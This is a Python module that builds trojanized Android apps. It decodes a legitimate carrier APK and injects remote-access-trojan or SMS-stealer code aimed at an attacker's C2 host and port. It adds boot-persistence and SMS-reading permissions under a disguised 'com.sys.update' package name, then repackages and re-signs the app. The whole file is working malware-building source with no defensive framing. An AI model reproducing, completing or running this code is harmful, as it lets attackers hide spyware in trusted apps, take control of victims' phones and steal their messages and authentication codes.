import os, subprocess
from lxml import etree

from .smali import rat_files, stealer_files

HERE = os.path.dirname(os.path.abspath(__file__))
KEYSTORE = os.path.join(HERE, "..", "keystore.jks")
STOREPASS, KEYPASS, ALIAS = "android", "android", "key"
ANDROID_NS = "http://schemas.android.com/apk/res/android"


def _ensure_keystore():
    if os.path.isfile(KEYSTORE):
        return
    subprocess.run([
        "keytool", "-genkeypair", "-keystore", KEYSTORE,
        "-alias", ALIAS, "-keyalg", "RSA", "-keysize", "2048",
        "-validity", "10000", "-storepass", STOREPASS, "-keypass", KEYPASS,
        "-dname", "CN=Android Debug,O=Android,C=US",
    ], check=True, capture_output=True)


def _patch_manifest(path, payload_type):
    tree = etree.parse(path)
    root = tree.getroot()
    app = root.find("application")
    idx = list(root).index(app)

    perms = ["android.permission.INTERNET", "android.permission.RECEIVE_BOOT_COMPLETED"]
    if payload_type == "stealer":
        perms += ["android.permission.READ_SMS"]

    for perm in perms:
        el = etree.Element("uses-permission")
        el.set(f"{{{ANDROID_NS}}}name", perm)
        root.insert(idx, el)
        idx += 1

    service = "com.sys.update.RatService" if payload_type == "rat" else "com.sys.update.StealerService"

    recv = etree.SubElement(app, "receiver")
    recv.set(f"{{{ANDROID_NS}}}name", "com.sys.update.BootReceiver")
    recv.set(f"{{{ANDROID_NS}}}exported", "true")
    itf = etree.SubElement(recv, "intent-filter")
    for action in ("android.intent.action.BOOT_COMPLETED", "android.intent.action.QUICKBOOT_POWERON"):
        a = etree.SubElement(itf, "action")
        a.set(f"{{{ANDROID_NS}}}name", action)

    svc = etree.SubElement(app, "service")
    svc.set(f"{{{ANDROID_NS}}}name", service)
    svc.set(f"{{{ANDROID_NS}}}exported", "false")

    tree.write(path, xml_declaration=True, encoding="utf-8")


def build_apk(carrier_path, payload_type, c2_host, c2_port, workdir):
    os.makedirs(workdir, exist_ok=True)
    _ensure_keystore()

    decoded = os.path.join(workdir, "decoded")
    subprocess.run(["apktool", "d", carrier_path, "-o", decoded, "-f"],
                   check=True, capture_output=True)

    files = rat_files(c2_host, c2_port) if payload_type == "rat" else stealer_files(c2_host, c2_port)
    for rel, content in files.items():
        dest = os.path.join(decoded, rel)
        os.makedirs(os.path.dirname(dest), exist_ok=True)
        with open(dest, "w", encoding="utf-8") as f:
            f.write(content)

    _patch_manifest(os.path.join(decoded, "AndroidManifest.xml"), payload_type)

    unsigned = os.path.join(workdir, "unsigned.apk")
    subprocess.run(["apktool", "b", decoded, "-o", unsigned, "-f"],
                   check=True, capture_output=True)

    aligned = os.path.join(workdir, "aligned.apk")
    subprocess.run(["zipalign", "-f", "4", unsigned, aligned],
                   check=True, capture_output=True)

    signed = os.path.join(workdir, "signed.apk")
    subprocess.run([
        "apksigner", "sign",
        "--ks", KEYSTORE, "--ks-pass", f"pass:{STOREPASS}",
        "--key-pass", f"pass:{KEYPASS}", "--ks-key-alias", ALIAS,
        "--out", signed, aligned,
    ], check=True, capture_output=True)
    return signed